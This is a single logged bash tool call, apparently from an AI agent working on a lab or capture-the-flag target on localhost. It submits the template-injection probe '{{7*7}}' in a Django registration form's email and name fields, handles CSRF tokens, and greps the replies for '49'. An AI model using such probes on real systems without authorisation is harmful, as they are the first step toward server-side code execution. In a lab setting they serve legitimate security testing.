# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"J=/tmp/pz.txt; B=http://127.0.0.1:32823\ntok(){ grep -o 'csrfmiddlewaretoken\" value=\"[^\"]*' \"$1\" | cut -d'\"' -f3; }\n# invalid email on step2 - error rendering may use Template\ncurl -s -b $J -c $J $B/accounts/register/step2/ -o /tmp/e2.html; P=$(tok /tmp/e2.html)\ncurl -s -b $J -c $J --data-urlencode \"csrfmiddlewaretoken=$P\" --data-urlencode 'email={{7*7}}' $B/accounts/register/step2/ -o /tmp/e2out.html -w 'invalid:%{http_code}\\n'\ngrep -nE 'welcome|{{|49|error|Enter a valid' /tmp/e2out.html | head -10\n# step1 with invalid short password and ssti name\ncurl -s -c /tmp/e3.txt $B/accounts/register/step1/ -o /tmp/e3.html; P3=$(tok /tmp/e3.html)\ncurl -s -b /tmp/e3.txt -c /tmp/e3.txt --data-urlencode \"csrfmiddlewaretoken=$P3\" --data-urlencode 'name={{7*7}}' --data-urlencode 'password=short' $B/accounts/register/step1/ -o /tmp/e3out.html -w 'badpass:%{http_code}\\n'\ngrep -nE 'welcome|{{|49|error|10 characters' /tmp/e3out.html | head -10"},"identifier":"probe_step2_invalid_email"}
```

